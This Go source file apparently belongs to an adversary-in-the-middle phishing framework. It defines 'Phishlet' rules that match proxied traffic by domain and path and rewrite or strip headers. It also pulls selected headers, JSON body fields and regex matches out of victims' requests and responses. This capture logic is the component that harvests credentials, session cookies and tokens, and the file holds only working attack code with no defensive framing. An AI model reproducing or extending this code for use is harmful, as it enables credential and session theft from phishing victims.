package core

import (
	"io"
	"net/http"
	"regexp"
	"strconv"
	"strings"
)

type PacketTrigger struct {
	Domains []string
	Paths   []*regexp.Regexp
}

type CaptureRule struct {
	Trigger          PacketTrigger
	RequestHeaders   []string
	ResponseHeaders  []string
	RequestBodyKeys  []string
	ResponseBodyKeys []string
	RequestBodyRegex []*regexp.Regexp
	ResponseBodyRegex []*regexp.Regexp
}

type HeaderModify struct {
	Set    map[string]string
	Remove []string
}

type ModifyRule struct {
	Trigger  PacketTrigger
	Request  HeaderModify
	Response HeaderModify
}

func compilePacketTrigger(domains *[]string, paths *[]string) (PacketTrigger, error) {
	t := PacketTrigger{}
	if domains != nil {
		t.Domains = *domains
	}
	if paths != nil {
		for _, p := range *paths {
			re, err := regexp.Compile(p)
			if err != nil {
				return t, err
			}
			t.Paths = append(t.Paths, re)
		}
	}
	return t, nil
}

func matchPacketTrigger(t PacketTrigger, hostname, path string) bool {
	hostOK := len(t.Domains) == 0
	for _, d := range t.Domains {
		if hostname == d || strings.HasSuffix(hostname, "."+d) || d == hostname {
			hostOK = true
			break
		}
	}
	if !hostOK {
		return false
	}
	if len(t.Paths) == 0 {
		return true
	}
	for _, re := range t.Paths {
		if re.MatchString(path) {
			return true
		}
	}
	return false
}

func headerMatches(name string, patterns []string) bool {
	for _, p := range patterns {
		if p == name {
			return true
		}
		if strings.HasSuffix(p, "*") {
			prefix := strings.TrimSuffix(p, "*")
			if strings.HasPrefix(name, prefix) {
				return true
			}
		}
	}
	return false
}

func (p *Phishlet) ApplyRequestModify(req *http.Request, origHost string) {
	path := req.URL.Path
	for _, rule := range p.modifyRules {
		if !matchPacketTrigger(rule.Trigger, origHost, path) {
			continue
		}
		for k, v := range rule.Request.Set {
			req.Header.Set(k, v)
		}
		for _, k := range rule.Request.Remove {
			req.Header.Del(k)
		}
	}
}

func (p *Phishlet) ApplyResponseModify(resp *http.Response, origHost string) {
	path := resp.Request.URL.Path
	for _, rule := range p.modifyRules {
		if !matchPacketTrigger(rule.Trigger, origHost, path) {
			continue
		}
		for k, v := range rule.Response.Set {
			resp.Header.Set(k, v)
		}
		for _, k := range rule.Response.Remove {
			resp.Header.Del(k)
		}
	}
}

func (p *Phishlet) CaptureRequest(req *http.Request, origHost string) map[string]string {
	out := make(map[string]string)
	path := req.URL.Path
	for _, rule := range p.captureRules {
		if !matchPacketTrigger(rule.Trigger, origHost, path) {
			continue
		}
		for name, vals := range req.Header {
			if len(vals) == 0 {
				continue
			}
			if headerMatches(name, rule.RequestHeaders) {
				out["req_header:"+name] = vals[0]
			}
		}
		if len(rule.RequestBodyKeys) > 0 || len(rule.RequestBodyRegex) > 0 {
			body, _ := io.ReadAll(req.Body)
			req.Body = io.NopCloser(strings.NewReader(string(body)))
			sbody := string(body)
			for _, key := range rule.RequestBodyKeys {
				if v := extractJSONField(sbody, key); v != "" {
					out["req_body:"+key] = v
				}
			}
			for i, re := range rule.RequestBodyRegex {
				if m := re.FindStringSubmatch(sbody); len(m) > 1 {
					out["req_body:regex:"+strconv.Itoa(i)] = m[1]
				}
			}
		}
	}
	return out
}

func (p *Phishlet) CaptureResponse(resp *http.Response, origHost string) map[string]string {
	out := make(map[string]string)
	if resp == nil || resp.Request == nil {
		return out
	}
	path := resp.Request.URL.Path
	for _, rule := range p.captureRules {
		if !matchPacketTrigger(rule.Trigger, origHost, path) {
			continue
		}
		for name, vals := range resp.Header {
			if len(vals) == 0 {
				continue
			}
			if headerMatches(name, rule.ResponseHeaders) {
				out["resp_header:"+name] = vals[0]
			}
		}
		if len(rule.ResponseBodyKeys) > 0 || len(rule.ResponseBodyRegex) > 0 {
			body, _ := io.ReadAll(resp.Body)
			resp.Body = io.NopCloser(strings.NewReader(string(body)))
			sbody := string(body)
			for _, key := range rule.ResponseBodyKeys {
				if v := extractJSONField(sbody, key); v != "" {
					out["resp_body:"+key] = v
				}
			}
			for i, re := range rule.ResponseBodyRegex {
				if m := re.FindStringSubmatch(sbody); len(m) > 1 {
					out["resp_body:regex:"+strconv.Itoa(i)] = m[1]
				}
			}
		}
	}
	return out
}

func extractJSONField(body, key string) string {
	re := regexp.MustCompile(`"` + regexp.QuoteMeta(key) + `"\s*:\s*"([^"]+)"`)
	m := re.FindStringSubmatch(body)
	if len(m) > 1 {
		return m[1]
	}
	return ""
}
